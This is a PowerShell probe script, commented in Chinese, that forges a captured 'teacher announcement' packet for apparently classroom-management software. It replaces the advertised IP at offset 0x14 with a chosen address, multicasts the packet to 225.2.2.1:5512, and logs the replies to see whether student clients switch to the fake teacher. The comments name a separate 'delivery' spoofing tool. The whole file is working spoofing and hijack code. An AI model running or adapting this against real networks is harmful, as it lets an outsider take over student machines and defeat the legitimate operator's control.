# probe_inject.ps1 — 一次性实验：向 225.2.2.1:5512 注入伪造教师 ANNO，同时收包观测
#
# 目的：验证「学生端会不会把 multicast 里那条 +0x14 的 IP 当成教师并改挂」。
# 本文件是实验探针，不是交付工具；交付工具在 src\discovery_spoof.ps1。
#
# 用法：powershell -NoProfile -ExecutionPolicy Bypass -File probe_inject.ps1 -AdvertiseIp 192.168.100.157 -Seconds 40
param(
    [string]$AdvertiseIp = '192.168.100.157',
    [string]$Group       = '225.2.2.1',
    [int]$Port           = 5512,
    [int]$IntervalMs     = 200,
    [int]$Seconds        = 40,
    [string]$LogPath     = ''
)
$ErrorActionPreference = 'Stop'
if (-not $LogPath) { $LogPath = Join-Path $PSScriptRoot ('probe_' + (Get-Date -Format 'HHmmss') + '.log') }
$log = New-Object System.Collections.Generic.List[string]
function L([string]$s) { $log.Add($s); Write-Host $s }

# --- 构造 72 字节教师 ANNO（抓包模板，+0x14 换成 AdvertiseIp） ---
# 逐字节照抄 captures/re-discovery.md §4.1 抓包原文（空格分隔，避免手抄漏字节）
$tplStr = '41 4e 4e 4f 01 00 00 00 01 00 00 00 00 00 00 00 00 00 00 00 c0 a8 64 6c 68 5e 19 00 00 00 00 00 00 00 00 00 01 00 00 00 f8 5c 19 00 74 7a 22 06 ca 01 0d 00 9c 5c 19 00 d0 5e 19 00 76 f0 7b 6f 03 00 00 80 ec 14 55 00'
$tpl = $tplStr -split '\s+'
if ($tpl.Count -ne 72) { throw "模板字节数 = $($tpl.Count)，应为 72" }
$anno = New-Object byte[] 72
for ($i = 0; $i -lt 72; $i++) { $anno[$i] = [Convert]::ToByte($tpl[$i], 16) }
$ipb = [System.Net.IPAddress]::Parse($AdvertiseIp).GetAddressBytes()
[Array]::Copy($ipb, 0, $anno, 0x14, 4)

# --- socket：绑 0.0.0.0:5512，join 组播 ---
$udp = New-Object System.Net.Sockets.UdpClient
$udp.Client.SetSocketOption([System.Net.Sockets.SocketOptionLevel]::Socket,
                            [System.Net.Sockets.SocketOptionName]::ReuseAddress, $true)
$udp.Client.Bind((New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Any, $Port)))
$udp.Client.ReceiveTimeout = 50
$grp = [System.Net.IPAddress]::Parse($Group)
$local = [System.Net.IPAddress]::Parse('192.168.100.157')
try { $udp.JoinMulticastGroup($grp, $local); L "[ok] join $Group on $local" }
catch { L "[warn] join 失败：$($_.Exception.Message)" }

$ep = New-Object System.Net.IPEndPoint($grp, $Port)
$remote = New-Object System.Net.IPEndPoint([System.Net.IPAddress]::Any, 0)
$t0 = Get-Date
$tx = 0
$rxBySrc = @{}
$seen = New-Object System.Collections.Generic.List[string]

L ("[info] advertise=$AdvertiseIp group=${Group}:$Port interval=${IntervalMs}ms seconds=$Seconds")
L ("[info] ANNO-HEX=" + (($anno | ForEach-Object { $_.ToString('x2') }) -join ''))

while (((Get-Date) - $t0).TotalSeconds -lt $Seconds) {
    [void]$udp.Send($anno, $anno.Length, $ep)
    $tx++
    $until = (Get-Date).AddMilliseconds($IntervalMs)
    while ((Get-Date) -lt $until) {
        try {
            $data = $udp.Receive([ref]$remote)
            $src = $remote.Address.ToString()
            $tag = if ($data.Length -ge 4) { [Text.Encoding]::ASCII.GetString($data, 0, 4) } else { '?' }
            $o08 = if ($data.Length -ge 12) { [BitConverter]::ToUInt32($data, 8) } else { 0 }
            $o14 = if ($data.Length -ge 0x18) { ($data[0x14..0x17] | ForEach-Object { $_.ToString() }) -join '.' } else { '' }
            $key = "$src/$tag"
            if (-not $rxBySrc.ContainsKey($key)) { $rxBySrc[$key] = 0 }
            $rxBySrc[$key]++
            if ($seen.Count -lt 40) { $seen.Add(("t+{0:F1}s  RX {1}:{2} len={3} tag={4} +08={5} +14={6}" -f ((Get-Date) - $t0).TotalSeconds, $src, $remote.Port, $data.Length, $tag, $o08, $o14)) }
        } catch { break }
    }
}
$udp.Close()

L ("[done] 发送 {0} 份；收包 {1} 帧" -f $tx, ($rxBySrc.Values | Measure-Object -Sum).Sum)
L "---- 收包按 源/标签 汇总 ----"
foreach ($k in ($rxBySrc.Keys | Sort-Object { -$rxBySrc[$_] })) { L ("  {0,-28} x{1}" -f $k, $rxBySrc[$k]) }
L "---- 前 40 帧明细 ----"
foreach ($s in $seen) { L "  $s" }
Set-Content -Path $LogPath -Value $log -Encoding UTF8
Write-Host "[log] $LogPath"
